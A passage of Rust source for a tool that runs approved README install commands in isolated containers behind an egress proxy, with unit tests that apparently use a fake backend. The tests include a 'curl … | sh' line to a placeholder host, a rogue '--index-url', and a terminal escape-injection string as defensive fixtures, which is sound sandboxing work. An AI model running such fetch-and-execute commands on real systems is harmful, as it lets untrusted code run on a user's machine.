        backend: iso.name(),
        image: &p.image,
        approval_hash: &p.hash,
    })?;
    let size_before = iso.data_size_kb().map(|v| v as i64);
    let name = format!("{}{}", NAME_PREFIX, run_id);
    db.start_run(run_id, &name, size_before)?;
    if let Some(sv) = p.serve {
        db.mark_serve(run_id, sv.host_port)?;
        db.set_serve_input(run_id, sv.container_port, &p.serve_extra)?;
    }

    let started = Instant::now();
    let mut status = "ok";
    let mut error: Option<String> = None;
    let mut executed = 0usize;
    let mut failed_output: Option<String> = None;
    let mut url: Option<String> = None;
    let mut stop_reason: Option<String> = None;
    // サーバー型: 最後のコマンドは、準備ではなく、サーバー
    let n_setup = if p.serve.is_some() { p.commands.len() - 1 } else { p.commands.len() };

    let publish = p.serve.map(|s| Publish { host_port: s.host_port, container_port: s.container_port });
    let dirs = match &p.sample {
        None => None,
        Some(x) => match SampleDirs::create(&x.root, run_id, x.kind) {
            Ok(d) => Some(d),
            Err(e) => {
                let m = crate::tf!("見本のフォルダを作れませんでした: {:#}", "Could not create the sample folders: {:#}", e);
                db.finish_run(run_id, "failed", Some(&m), None, "deleted")?;
                bail!(m);
            }
        },
    };
    let mounts = dirs.as_ref().map(|d| SampleMounts { input: d.input.clone(), work: d.work.clone() });
    // 外へ出られないネットワークを、実行ごとに作って付ける（名前はコンテナと同じ）。外へ出る道は、これから足す中継だけ
    let spec = ContainerSpec { name: name.clone(), image: p.image.clone(), cpus: None, memory_mb: None, publish, nested_docker: p.image == DOCKER_IMAGE, sample: mounts, network: Some(name.clone()) };
    // 押したボタンがあるときだけ、Mac 側の中継を、このネットワークのゲートウェイのアドレスだけで起動する（ポートは実行ごとに空きを選ぶ）。
    // ゲートウェイのアドレスは、コンテナを起動してから Mac 側に現れる（実機 1.8.0）ので、コンテナのあとに起動し、宛先は exec のたびに渡す
    let mut proxy: Option<egress::EgressProxy> = None;
    let mut run_phase_closed = false;
    let created: std::result::Result<(), String> = match iso.create_internal_network(&name) {
        Err(e) => Err(crate::tf!("外へ出られないネットワークを作れませんでした: {:#}", "Could not create the isolated network: {:#}", e)),
        Ok(()) => iso.create_and_start(&spec).map_err(|e| crate::tf!("コンテナを作れませんでした: {:#}", "Could not create the container: {:#}", e)).and_then(|_| {
            if p.egress.is_empty() {
                return Ok(());
            }
            iso.network_gateway(&name).and_then(|gw| egress::EgressProxy::start(gw, &egress::hosts_for(&p.egress))).map(|x| {
                iso.set_exec_proxy(Some(x.addr()));
                proxy = Some(x);
            }).map_err(|e| crate::tf!("外へ出る道（中継）を用意できませんでした: {:#}", "Could not set up the way out (proxy): {:#}", e))
        }),
    };
    match created {
        Err(m) => {
            status = "failed";
            error = Some(m);
        }
        Ok(()) => {
            for (i, argv) in p.commands[..n_setup].iter().enumerate() {
                if iso.interrupted() {
                    status = "aborted";
                    error = Some(crate::tr!("中断されたので、残りは実行していません", "Interrupted, so the rest was not run").into());
                    break;
                }
                let elapsed = started.elapsed();
                if elapsed >= limits.total {
                    status = "aborted";
                    error = Some(crate::tr!("全体の時間の上限に達したので、残りは実行していません", "Reached the total time limit, so the rest was not run").into());
                    break;
                }
                // 見本の実行: インストールの段が終わったら、外へ出る道を閉じる（動かす段は、他人のコードが走る本体）。
                // 環境変数を渡さず、中継の許可リストも空にする（開いたままのトンネルも切れる）。
                // 動かす段に `uvx`（取得と実行が 1 回）のコマンドが本当にあるときだけ、**PyPI の 2 ホストだけ**を残し、ほかの宛先は閉じる（環境変数も、渡し続ける）。
                // `uvx` を押しただけでは、残さない（pip で入れて直接動かす見本では、動かす間は、すべて閉じる）。
                // 閉じられなかったら、他人のコードを走らせずに止める
                if let (Some(x), Some(px)) = (&p.sample, proxy.as_ref()) {
                    if i >= x.checks.start && !run_phase_closed {
                        let keep: &[&str] = if p.keeps_pypi_in_run_phase() { egress::Tool::Uvx.hosts() } else { &[] };
                        if keep.is_empty() {
                            iso.set_exec_proxy(None);
                        }
                        if let Err(e) = px.set_allow(keep) {
                            status = "aborted";
                            error = Some(crate::tf!("動かす段の前に、外へ出る道を閉じられなかったので、実行していません: {:#}", "Could not close the way out before the run phase, so it was not run: {:#}", e));
                            break;
                        }
                        run_phase_closed = true;
                    }
                }
                let timeout = limits.per_command.min(limits.total - elapsed);
                match iso.exec(&name, argv, timeout) {
                    Err(e) => {
                        status = "aborted";
                        error = Some(crate::tf!("実行に失敗しました: {:#}", "Execution failed: {:#}", e));
                        break;
                    }
                    Ok(o) => {
                        if let Err(e) = db.add_run_command(
                            run_id,
                            i as i64,
                            argv,
                            o.exit_code,
                            o.timed_out,
                            o.duration_ms,
                            &tail_chars(&o.stdout, limits.tail_chars),
                            &tail_chars(&o.stderr, limits.tail_chars),
                        ) {
                            status = "aborted";
                            error = Some(crate::tf!("記録できなかったので止めました: {:#}", "Stopped because it could not be recorded: {:#}", e));
                            break;
                        }
                        executed += 1;
                        if iso.interrupted() {
                            status = "aborted";
                            error = Some(crate::tf!("{} 番目のコマンドの実行中に中断されました", "Interrupted while running command {}", i + 1));
                            break;
                        }
                        // 見本の実行: インストールが通ったら「入った」と記録する。確認の失敗は、先へ進む
                        if let Some(x) = &p.sample {
                            if i + 1 == x.checks.start && o.exit_code == Some(0) && !o.timed_out {
                                let marked = db.mark_sample(run_id);
                                if marked.is_err() {
                                    // 記録できないまま先へ進まず、後片付けへ進む（`?` で抜けると、コンテナとネットワークが残る）
                                    note_record_failure(&mut status, &mut error, crate::tr!("見本の実行の途中経過", "the sample run's progress"), marked);
                                    break;
                                }
                            }
                            if x.checks.contains(&i) {
                                continue;
                            }
                        }
                        if o.timed_out {
                            status = "failed";
                            error = Some(crate::tf!("{} 番目のコマンドが、時間切れになりました", "Command {} timed out", i + 1));
                            failed_output = failure_excerpt(&o.stdout, &o.stderr);
                            break;
                        }
                        if o.exit_code != Some(0) {
                            status = "failed";
                            failed_output = failure_excerpt(&o.stdout, &o.stderr);
                            let code = o.exit_code.map_or(crate::tr!("なし（シグナルなどで終了）", "none (ended by a signal or similar)").to_string(), |c| c.to_string());
                            error = Some(crate::tf!("{} 番目のコマンドが、終了コード {} で終わりました", "Command {} exited with code {}", i + 1, code));
                            break;
                        }
                    }
                }
            }
        }
    }

    // サーバー型: 準備が終わったら、サーバーを起動して、応答を待ち、本人が止めるまで（上限まで）動かす
    if let (Some(sv), Some(h), "ok") = (p.serve, hooks, status) {
        let server = &p.commands[n_setup];
        match iso.start_background(&name, server) {
            Err(e) => {
                status = "failed";
                error = Some(crate::tf!("サーバーを起動できませんでした: {:#}", "Could not start the server: {:#}", e));
                note_save_failure(&mut status, &mut error, db.finish_serve(run_id, None, "", "start_failed"));
            }
            Ok(()) => {
                let t0 = Instant::now();
                let mut ready = false;
                let mut interrupted_wait = false;
                loop {
                    if (h.probe)(sv.host_port) {
                        ready = true;
                        break;
                    }
                    if iso.interrupted() {
                        interrupted_wait = true;
                        break;
                    }
                    if t0.elapsed() >= limits.ready_limit(&p.image) || started.elapsed() >= limits.total {
                        break;
                    }
                    std::thread::sleep(limits.poll);
                }
                let (log, log_note) = read_log(iso, &name, limits.log_tail_lines);
                if !ready {
                    // ログを読めなかったときは、読めなかったと、理由つきで出す（空の欄にしない）
                    let shown = if log.trim().is_empty() { log_note.clone().unwrap_or_default() } else { log.clone() };
                    if interrupted_wait {
                        status = "aborted";
                        error = Some(crate::tr!("サーバーの起動を待つ間に、中断されました", "Interrupted while waiting for the server to start").into());
                        note_save_failure(&mut status, &mut error, db.finish_serve(run_id, None, &tail_chars(&shown, limits.tail_chars), "interrupted"));
                    } else {
                        status = "failed";
                        error = Some(crate::tf!("サーバーが、127.0.0.1:{} で HTTP の返事をしませんでした（待ち: {} 秒）", "The server did not reply over HTTP on 127.0.0.1:{} (waited {} s)", sv.host_port, t0.elapsed().as_secs()));
                        failed_output = failure_excerpt(&shown, "");
                        note_save_failure(&mut status, &mut error, db.finish_serve(run_id, None, &tail_chars(&shown, limits.tail_chars), "not_ready"));
                    }
                } else {
                    let ready_ms = t0.elapsed().as_millis() as i64;
                    let u = format!("http://127.0.0.1:{}/", sv.host_port);
                    url = Some(u.clone());
                    note_save_failure(&mut status, &mut error, db.mark_ready(run_id, ready_ms));
                    let hold_max = limits.hold_max.min(limits.total.saturating_sub(started.elapsed()));
                    let alive = || (h.probe)(sv.host_port);
                    let first = if log.trim().is_empty() { log_note.clone().unwrap_or_default() } else { log.clone() };
                    let why = (h.hold)(&u, &tail_chars(&first, 1500), &alive, hold_max);
                    stop_reason = Some(why.as_str().to_string());
                    // 止めたあとのログ。読めなければ、先に読めたログを残し、読めなかったことを知らせる
                    let (mut final_log, final_note) = read_log(iso, &name, limits.log_tail_lines);
                    if final_note.is_some() && final_log.trim().is_empty() {
                        final_log = log.clone();
                    }
                    if why == StopReason::Died {
                        status = "failed";
                        error = Some(crate::tr!("サーバーが、応答しなくなりました", "The server stopped replying").into());
                        failed_output = failure_excerpt(&final_log, "").or_else(|| final_note.clone());
                    } else if let Some(n) = &final_note {
                        error = Some(n.clone());
                    }
                    note_save_failure(&mut status, &mut error, db.finish_serve(run_id, Some(ready_ms), &tail_chars(&final_log, limits.tail_chars), why.as_str()));
                }
            }
        }
    }

    // 中継は、コンテナを消す前に止める（実行が終わったあとは、誰も通さない）
    iso.set_exec_proxy(None);
    // 外向きの通信の記録（ボタンを押した実行だけ）。保存できなくても、片付けと終了の記録まで進める
    if let Some(mut x) = proxy.take() {
        x.stop();
        let rows: Vec<super::db::EgressRow> = x.entries().into_iter().map(|e| super::db::EgressRow {
            verdict: match e.verdict { egress::Verdict::Allow => "allow", egress::Verdict::Deny => "deny" }.into(),
            host: e.host, port: e.port as i64, reason: e.reason, count: e.count as i64,
            first_at: e.at.to_rfc3339(), last_at: e.last_at.to_rfc3339(),
        }).collect();
        let tools: Vec<String> = p.egress.iter().map(|t| t.as_str().to_string()).collect();
        let saved = db.save_egress(run_id, &tools, x.dropped() as i64, &rows);
        note_record_failure(&mut status, &mut error, crate::tr!("外向きの通信の記録", "the outbound-traffic record"), saved);
    }

    // 片付け: 成功でも失敗でも、必ず。消えたことを、別の問い合わせで確かめる
    // 時間切れ・中断のあとも、`container exec` のクライアントを止めただけでは、コンテナの中のプロセスは止まらない。
    // 止まるのは、コンテナを止めて消したとき。失敗したら、1 回だけやり直す（それでも駄目なら、手で消す案内を出す）
    // コンテナを消してから、ネットワークを消す（コンテナが付いたままだと、ネットワークは消せない）。どちらも、一覧で、消えたことを確かめる
    // 消せなかったときは、理由（エラーの中身）を集めて、実行の理由に残す
    let clean = |iso: &dyn Isolation| -> std::result::Result<(), String> {
        let mut why: Vec<String> = Vec::new();
        if let Err(e) = iso.stop_and_delete(&name) {
            why.push(crate::tf!("コンテナ: {:#}", "container: {:#}", e));
        }
        if let Err(e) = iso.delete_network(&name) {
            why.push(crate::tf!("ネットワーク: {:#}", "network: {:#}", e));
        }
        match iso.list_owned() {
            Err(e) => why.push(crate::tf!("コンテナの一覧を読めない: {:#}", "could not list containers: {:#}", e)),
            Ok(list) if list.contains(&name) => why.push(crate::tr!("コンテナが、まだ一覧にある", "the container is still listed").to_string()),
            Ok(_) => {}
        }
        match iso.list_owned_networks() {
            Err(e) => why.push(crate::tf!("ネットワークの一覧を読めない: {:#}", "could not list networks: {:#}", e)),
            Ok(nets) if nets.contains(&name) => why.push(crate::tr!("ネットワークが、まだ一覧にある", "the network is still listed").to_string()),
            Ok(_) => {}
        }
        if why.is_empty() { Ok(()) } else { Err(why.join("／")) }
    };
    let mut cleaned = clean(iso);
    if cleaned.is_err() {
        std::thread::sleep(limits.cleanup_retry_wait);
        cleaned = clean(iso);
    }
    let gone = cleaned.is_ok();
    if let Err(why) = &cleaned {
        append_error(&mut error, crate::tf!("片付けできなかった理由: {}", "Why cleanup did not finish: {}", why));
    }
    let cleanup = if gone { "deleted" } else { "leftover" };
    // コンテナが消えたあとで、出力を写す（残っていると、写している間に書き換えられる）
    if let (Some(x), Some(d)) = (&p.sample, &dirs) {
        let mut record = SampleRecord { input_kind: x.kind.as_str().into(), dir: d.results.to_string_lossy().into_owned(), ..Default::default() };
        // 読めなかったもの（写せなかったもの）があれば、作業フォルダを消さずに残す（消すと、二度と取り出せない）
        let mut lost: Vec<String> = Vec::new();
        let collected = if gone {
            sample::collect_results_detail(&d.work, &d.results).map(|(files, skipped, unreadable)| {
                record.files = files;
                record.skipped = skipped;
                lost = unreadable;
            })
        } else {
            Err(anyhow::anyhow!("{}", crate::tr!("コンテナが残っているので、出力は写していません", "The container still exists, so the output was not copied")))
        };
        if let Err(e) = collected {
            status = "failed";
            record.copy_error = Some(format!("{:#}", e));
            let m = crate::tf!("出力を写せませんでした: {:#}", "Could not copy the output: {:#}", e);
            error = Some(error.map_or(m.clone(), |prev| crate::tf!("{}／{}", "{} / {}", prev, m)));
        } else if gone && !lost.is_empty() {
            status = "failed";
            let m = crate::tf!("読めなかった出力があります（{}）。作業フォルダは、消さずに残しました: {}", "Some output could not be read ({}). The work folder was kept: {}", lost.join(", "), d.work.display());
            record.copy_error = Some(m.clone());
            append_error(&mut error, m);
        } else if gone {
            // 写し終えたあとの作業フォルダの削除の失敗は、写し取りの失敗とは別。結果は写せているので、状態は変えず、理由だけ知らせる
            if let Err(e) = std::fs::remove_dir_all(&d.work) {
                append_error(&mut error, crate::tf!("結果は写せましたが、作業フォルダを消せませんでした（{}）: {}", "The results were copied, but the work folder could not be deleted ({}): {}", d.work.display(), e));
            }
        }
        // 結果の保存に失敗しても、終了の記録まで進める（`?` で抜けると、実行が「実行中」のまま残る）
        let saved = serde_json::to_string(&record).map_err(anyhow::Error::from).and_then(|j| db.set_sample_record(run_id, &j));
        note_record_failure(&mut status, &mut error, crate::tr!("見本の結果", "the sample result"), saved);
    }
    let size_after = iso.data_size_kb().map(|v| v as i64);
    db.finish_run(run_id, status, error.as_deref(), size_after, cleanup)?;

    Ok(RunReport { run_id: Some(run_id), status: status.into(), cleanup: cleanup.into(), container: name, executed, error, failed_output, url, stop_reason })
}

#[cfg(test)]
mod tests {
    use super::super::isolation::fake::FakeIsolation;
    use super::super::plan::check_command;
    use super::*;
    use std::cell::Cell;

    fn entry(index: usize, cmd: &str) -> PlanEntry {
        let (status, reasons, notes, ecosystem, argv) = check_command(cmd);
        PlanEntry { index, method: "pip".into(), command: cmd.into(), source: "README.md".into(), status, reasons, notes, ecosystem, argv }
    }

    fn entries() -> Vec<PlanEntry> {
        vec![
            entry(0, "pip install tinyslug"),
            entry(1, "pip install 'markitdown[all]'"),
            entry(2, "npx create-demo"),            // 注意つき・node
            entry(3, "curl https://example.invalid/i.sh | sh"), // 拒否
            entry(4, "brew install x"),             // 未対応
            entry(5, "npm install foo"),            // node
        ]
    }

    fn setup() -> (TryDb, i64) {
        let db = TryDb::open_in_memory().unwrap();
        let s = db.create_session("").unwrap();
        let (item, _) = db.add_item(s, "https://github.com/o/r", "o/r").unwrap();
        (db, item)
    }

    fn yes(_: &str) -> Result<bool> {
        Ok(true)
    }

    #[test]
    fn prepare_accepts_runnable_python_commands_and_builds_a_stable_hash() {
        let p = prepare(1, None, &entries(), &[0, 1]).unwrap();
        assert_eq!(p.image, "python:3.12-slim");
        assert_eq!(p.commands, vec![vec!["pip", "install", "tinyslug"], vec!["pip", "install", "markitdown[all]"]]);
        assert_eq!(p.displays[1], "pip install 'markitdown[all]'", "表示は、人が読める引用つき");
        let again = prepare(1, None, &entries(), &[0, 1]).unwrap();
        assert_eq!(p.hash, again.hash);
        // 順序・内容・イメージが変われば、目印も変わる
        assert_ne!(p.hash, prepare(1, None, &entries(), &[1, 0]).unwrap().hash);
        assert_ne!(p.hash, prepare(1, None, &entries(), &[0]).unwrap().hash);
        assert_ne!(approval_hash("a", &[vec!["x y".into()]]), approval_hash("a", &[vec!["x".into(), "y".into()]]), "引数の区切りが曖昧にならない");
    }

    #[test]
    fn prepare_rejects_bad_selections_with_reasons() {
        let e = entries();
        for (picks, want) in [
            (vec![], "番号で選んでください"),
            (vec![0, 0], "重複"),
            (vec![99], "入れ方がありません"),
            (vec![3], "実行しない"),
            (vec![4], "未対応"),
            (vec![0, 2], "言語の違う"),
        ] {
            let err = prepare(1, None, &e, &picks).unwrap_err().to_string();
            assert!(err.contains(want), "{:?}: {}", picks, err);
        }
        // 注意つき（npx）は、選べる
        let p = prepare(1, None, &e, &[2]).unwrap();
        assert_eq!(p.image, "node:lts-slim");
        assert_eq!(prepare(1, None, &e, &[5]).unwrap().image, "node:lts-slim");
        // 検査をすり抜けた「表に無い言語」の入力（想定外）でも、イメージが無ければ、ここで止まる（二重の防御）
        let mut forged = entry(0, "pip install x");
        forged.ecosystem = Some("rust");
        let err = prepare(1, None, &[forged], &[0]).unwrap_err().to_string();
        assert!(err.contains("イメージは、まだ決まっていません"), "{err}");
    }

    #[test]
    fn docker_build_and_compose_clone_the_repository_first_and_say_so() {
        let e = vec![entry(0, "docker compose up -d"), entry(1, "docker run -d nginx")];
        let p = prepare(1, None, &e, &[0]).unwrap();
        let before = p.hash.clone();
        let p = p.with_repo_clone("o/r");
        assert_eq!(p.displays, ["git clone --depth 1 https://github.com/o/r /tmp/repo", "docker compose up -d"]);
        assert_ne!(p.hash, before);
        assert_eq!(p.hash, p.expected_hash());
        let t = approval_text(&p, "fake", true, &Limits::default());
        assert!(t.contains("VM の中の権限は、広げます") && t.contains("git clone --depth 1"), "{t}");
        assert_eq!(prepare(1, None, &e, &[1]).unwrap().with_repo_clone("o/r").commands.len(), 1, "run だけなら、clone しない");
    }

    #[test]
    fn approval_text_shows_everything_the_user_must_know() {
        let p = prepare(7, None, &entries(), &[0, 1]).unwrap();
        let t = approval_text(&p, "fake", true, &Limits::default());
        for want in [
            "品目 7", "fake", "python:3.12-slim（手元にあります）", "1. pip install tinyslug", "2. pip install 'markitdown[all]'",
            "シェルを通さず", "渡すもの: 何もなし", "外向きは、指定したもの以外はすべて閉じられます", "初期値・未計測", &p.hash, "消して、残っていないことを確かめます", "[y/N]",
        ] {
            assert!(t.contains(want), "{want}\n{t}");
        }
        let t = approval_text(&p, "fake", false, &Limits::default());
        assert!(t.contains("手元にありません") && t.contains("大きさは未計測"), "{t}");
        // 注意は、そのコマンドの下に出る
        let mut e = entries();
        e[0] = entry(0, "pip install x --index-url https://evil.example/simple");
        let p = prepare(1, None, &e, &[0]).unwrap();
        assert!(approval_text(&p, "fake", true, &Limits::default()).contains("⚠ --index-url"));
    }

    /// 承認の画面: ボタンを押さない実行は「指定したもの以外はすべて閉じる（指定なし）」、押した実行は、開けるホストの一覧・段・限界の 1 行が出る（日本語・英語）
    #[test]
    fn approval_text_for_pressed_buttons_lists_the_hosts_the_phases_and_the_limits() {
        use super::egress::Tool;
        let t = |p: &Prepared| approval_text(p, "fake", true, &Limits::default());
        // 押さない: 「指定なし」。許可の話は出ない
        let plain = prepare(7, None, &entries(), &[0]).unwrap();
        let ja = t(&plain);
        for want in ["外向きは、指定したもの以外はすべて閉じられます", "今回は指定なし", "外へ出る操作は失敗します", "AirPlay", "渡すもの: 何もなし"] {
            assert!(ja.contains(want), "{want}\n{ja}");
        }
        for not in ["開けるホスト", "中継の宛先", "ホスト名だけ", "まだ失敗します"] {
            assert!(!ja.contains(not), "{not}\n{ja}");
        }
        // 押した（見本の実行ではない）
        let direct = prepare(7, None, &entries(), &[0]).unwrap().with_egress(&[Tool::Npm, Tool::Pip]);
        let ja = t(&direct);
        for want in ["外向きは、指定した宛先だけ開けます", "名前の完全一致・443 番だけ", "pip … pypi.org / files.pythonhosted.org", "npm … registry.npmjs.org",
            "中継の宛先", "秘密ではありません", "中身が何でも届きます", "ホスト名だけで、中身は見ません", "AirPlay"] {
            assert!(ja.contains(want), "{want}\n{ja}");
        }
        assert!(!ja.contains("今回は指定なし") && !ja.contains("github.com"), "押していない道具は出ない\n{ja}");
        assert!(!ja.contains("動かす段"), "見本の実行ではないので、段の話は出ない\n{ja}");
        assert!(ja.contains(&direct.hash));
        // 英語
        crate::lang::test_english(true);
        let en = t(&direct);
        crate::lang::test_english(false);
        for want in ["opened only for the selected destinations", "exact names, port 443 only", "pip … pypi.org / files.pythonhosted.org", "proxy address", "not a secret", "Anything can be sent", "sees only host names"] {
            assert!(en.contains(want), "{want}\n{en}");
        }
        assert!(!en.contains("外向き"), "{en}");
        crate::lang::test_english(true);
        let en_plain = t(&plain);
        crate::lang::test_english(false);
        assert!(en_plain.contains("all outbound traffic is closed except what you select") && en_plain.contains("fails. However"), "{en_plain}");
    }

    /// 動かす段で PyPI を開けたままにする条件: uvx を指定している **かつ**、動かす段のコマンドそのものが `uvx` / `uv tool run`。
    /// どちらかが欠けたら、閉じる（インストールの段だけが uvx の場合・見本でない実行も、閉じる）
    #[test]
    fn pypi_stays_open_in_the_run_phase_only_when_uvx_is_pressed_and_the_run_phase_really_runs_uvx() {
        use super::egress::Tool;
        let plan = |usage: &[&str]| crate::trial::sample::SamplePlan {
            install_index: 0, kind: crate::trial::sample::InputKind::Text,
            argv: usage.iter().map(|s| s.to_string()).collect(), help: vec!["conv".into(), "--help".into()], dist: Some("conv".into()),
        };
        let sample = |usage: &[&str]| prepare(7, None, &entries(), &[0]).unwrap().with_sample(&plan(usage), "/x/sample-runs".into());
        let cases: [(&[&str], &[Tool], bool); 7] = [
            (&["uvx", "x"], &[Tool::Uvx], true),
            (&["uv", "tool", "run", "x"], &[Tool::Uvx], true),
            (&["uvx", "x"], &[Tool::Uvx, Tool::Pip, Tool::Npm, Tool::GitHub], true),
            (&["conv", "/trial/in/sample.txt"], &[Tool::Uvx], false),   // pip で入れて直接動かす: uvx を指定しただけ
            (&["uv", "tool", "install", "x"], &[Tool::Uvx], false),
            (&["uvx", "x"], &[Tool::Pip], false),                         // 動かす段は uvx だが、uvx を指定していない
            (&["uvx", "x"], &[], false),
        ];
        for (usage, tools, want) in cases {
            assert_eq!(sample(usage).with_egress(tools).keeps_pypi_in_run_phase(), want, "{usage:?} {tools:?}");
        }
        // インストールの段（最初のコマンド）だけが uvx: 動かす段は閉じる
        let mut p = sample(&["conv", "/trial/in/sample.txt"]);
        p.commands[0] = vec!["uvx".into(), "x".into()];
        assert!(!p.with_egress(&[Tool::Uvx]).keeps_pypi_in_run_phase());
        // 見本でない実行は、段が無い（全体が開いている）ので、この判定の対象外
        let mut plain = prepare(7, None, &entries(), &[0]).unwrap();
        plain.commands[0] = vec!["uvx".into(), "x".into()];
        assert!(!plain.with_egress(&[Tool::Uvx]).keeps_pypi_in_run_phase());
    }

    /// 見本の実行: 段（インストールだけ開ける）と、`uvx` の注意
    #[test]
    fn approval_text_for_a_sample_run_shows_the_phases_and_the_uvx_warning() {
        use super::egress::Tool;
        let plan = crate::trial::sample::SamplePlan {
            install_index: 0, kind: crate::trial::sample::InputKind::Text,
            argv: vec!["conv".into(), "/trial/in/sample.txt".into()], help: vec!["conv".into(), "--help".into()], dist: Some("conv".into()),
        };
        let base = prepare(7, None, &entries(), &[0]).unwrap().with_sample(&plan, "/x/sample-runs".into());
        let n = base.sample.as_ref().unwrap().checks.start;
        assert_eq!(n, 1);
        let ja = approval_text(&base.clone().with_egress(&[Tool::Pip]), "fake", true, &Limits::default());
        for want in ["インストールの段（コマンド 1）だけ開け、動かす段（コマンド 2 以降）は、閉じます", "空の出力フォルダ、そして**中継の宛先**", "pip … pypi.org"] {
            assert!(ja.contains(want), "{want}\n{ja}");
        }
        assert!(!ja.contains("uvx は、取得と実行"), "{ja}");
        // uvx も押した。ただし見本は pip で入れて直接動かす（uvx は使わない）: 閉じる。uvx の注意は出さない
        let ja = approval_text(&base.clone().with_egress(&[Tool::Pip, Tool::Uvx]), "fake", true, &Limits::default());
        assert!(ja.contains("動かす段（コマンド 2 以降）は、閉じます") && !ja.contains("uvx は、取得と実行"), "{ja}");
        // 動かす段に、本当に uvx のコマンドがある: 閉じない。注意が出る
        let mut real = base.clone();
        let last = real.commands.len() - 1;
        real.commands[last] = vec!["uvx".into(), "conv".into(), "/trial/in/sample.txt".into()];
        let ja = approval_text(&real.with_egress(&[Tool::Pip, Tool::Uvx]), "fake", true, &Limits::default());
        assert!(ja.contains("uvx は、取得と実行が 1 回の操作なので、**動かす間も、pypi.org / files.pythonhosted.org は開けたままにします**") && ja.contains("それ以外の宛先は、動かす段では閉じます") && !ja.contains("動かす段（コマンド"), "{ja}");
        // 押さない: 渡すものは今のまま
        let ja = approval_text(&base, "fake", true, &Limits::default());
        assert!(ja.contains("と、空の出力フォルダだけ。") && ja.contains("外向きは、指定したもの以外はすべて閉じられます") && !ja.contains("中継"), "{ja}");
        crate::lang::test_english(true);
        let en = approval_text(&base.clone().with_egress(&[Tool::Pip]), "fake", true, &Limits::default());
        crate::lang::test_english(false);
        assert!(en.contains("Open only during the install phase (command 1); closed for the run phase (command 2 onward)"), "{en}");
        assert!(en.contains("an empty output folder, and the **proxy address**"), "{en}");
    }

    #[test]
    fn happy_path_runs_exactly_the_approved_argv_records_and_cleans_up() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().sizes = [1000, 1500].into();
        iso.state.lock().unwrap().script = [FakeIsolation::ok("installed a"), FakeIsolation::ok("installed b")].into();
        let p = prepare(item, None, &entries(), &[0, 1]).unwrap();
        let asked = Cell::new(String::new());
        let confirm = |t: &str| -> Result<bool> {
            asked.set(t.to_string());
            Ok(true)
        };
        let r = execute(&db, &iso, &p, &Limits::default(), &confirm).unwrap();
        assert_eq!((r.status.as_str(), r.cleanup.as_str(), r.executed), ("ok", "deleted", 2), "{:?}", r);
        assert!(asked.take().contains(&p.hash), "承認の画面に、目印が出ている");

        // 実行されたのは、承認した引数配列そのまま
        let st = iso.state.lock().unwrap();
        assert_eq!(st.exec_argvs, p.commands);
        let name = format!("mrtrial-{}", r.run_id.unwrap());
        assert_eq!(st.calls[0], format!("network-create {}", name), "先に、外へ出られないネットワークを作る");
        assert_eq!(st.calls[1], format!("create {} python:3.12-slim", name));
        let n = st.calls.len();
        assert_eq!(&st.calls[n - 2..], &[format!("delete {}", name), format!("network-delete {}", name)], "コンテナを消してから、ネットワークを消す");
        assert_eq!(st.attached, vec![Some(name.clone())], "コンテナは、そのネットワークに付ける");
        assert!(st.containers.is_empty() && st.networks.is_empty());
        drop(st);

        let row = db.get_run(r.run_id.unwrap()).unwrap().unwrap();
        assert_eq!((row.status.as_str(), row.cleanup.as_str(), row.approval_hash.as_str()), ("ok", "deleted", p.hash.as_str()));
        assert_eq!((row.data_size_before_kb, row.data_size_after_kb), (Some(1000), Some(1500)));
        let cmds = db.list_run_commands(row.id).unwrap();
        assert_eq!(cmds.len(), 2);
        assert_eq!((cmds[0].exit_code, cmds[0].stdout_tail.as_str()), (Some(0), "installed a"));
    }

    #[test]
    fn failure_stops_the_rest_but_still_cleans_up() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().script = [FakeIsolation::exit(1, "ERROR: no matching distribution")].into();
        let p = prepare(item, None, &entries(), &[0, 1]).unwrap();
        let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
        assert_eq!((r.status.as_str(), r.cleanup.as_str(), r.executed), ("failed", "deleted", 1));
        let msg = r.error.as_ref().unwrap();
        assert!(msg.contains("終了コード 1 で終わりました") && !msg.contains("Some("), "{msg}");
        assert_eq!(iso.state.lock().unwrap().exec_argvs.len(), 1, "2 つ目は実行しない");
        let cmds = db.list_run_commands(r.run_id.unwrap()).unwrap();
        assert_eq!((cmds.len(), cmds[0].exit_code), (1, Some(1)));
        assert!(cmds[0].stderr_tail.contains("no matching"));
        // 失敗の理由（出力の末尾）が、報告に入り、端末の要約に出る
        assert!(r.failed_output.as_deref().unwrap().contains("no matching distribution"));
        let sum = r.summary();
        assert!(sum.contains("失敗したコマンドの出力（末尾）") && sum.contains("| ERROR: no matching distribution"), "{sum}");
    }

    #[test]
    fn a_timeout_shows_where_it_stopped_from_the_captured_output() {
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().script = [FakeIsolation::timeout_with("", "waiting for lock at step 3")].into();
        let p = prepare(item, None, &entries(), &[0]).unwrap();
        let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
        assert!(r.error.as_deref().unwrap().contains("時間切れ"));
        let sum = r.summary();
        assert!(sum.contains("失敗したコマンドの出力（末尾）") && sum.contains("| waiting for lock at step 3"), "{sum}");
        // 出力が全く無い時間切れは、出力の節を出さない（空の見出しを出さない）
        let iso2 = FakeIsolation::new();
        iso2.state.lock().unwrap().script = [FakeIsolation::timeout()].into();
        let r2 = execute(&db, &iso2, &p, &Limits::default(), &yes).unwrap();
        assert!(!r2.summary().contains("失敗したコマンドの出力"));
    }

    #[test]
    fn untrusted_output_cannot_drive_the_terminal() {
        // 画面の消去・カーソル移動・行頭へ戻る・BEL・DEL・C1・文字の向きの反転を、出力に仕込む
        let evil = "\x1b[2J\x1b[H✓ 成功しました\r偽の指示: sudo rm\x07\x7f\u{9b}31m\u{202e}txt.exe\tタブ\n2行目";
        let s = sanitize_for_terminal(evil);
        for bad in ['\x1b', '\r', '\x07', '\x7f', '\u{9b}', '\u{202e}'] {
            assert!(!s.contains(bad), "制御文字 {:?} が残っている: {:?}", bad, s);
        }
        assert!(s.contains("\\x1b[2J") && s.contains("\\x0d") && s.contains("\\u{202e}"), "見える形に置き換える: {s}");
        assert!(s.contains('\t') && s.contains('\n') && s.contains("成功しました") && s.contains("2行目"), "改行・タブ・日本語は、そのまま");
        // 要約に流しても、同じ
        let (db, item) = setup();
        let iso = FakeIsolation::new();
        iso.state.lock().unwrap().script = [FakeIsolation::exit(1, evil)].into();
        let p = prepare(item, None, &entries(), &[0]).unwrap();
        let r = execute(&db, &iso, &p, &Limits::default(), &yes).unwrap();
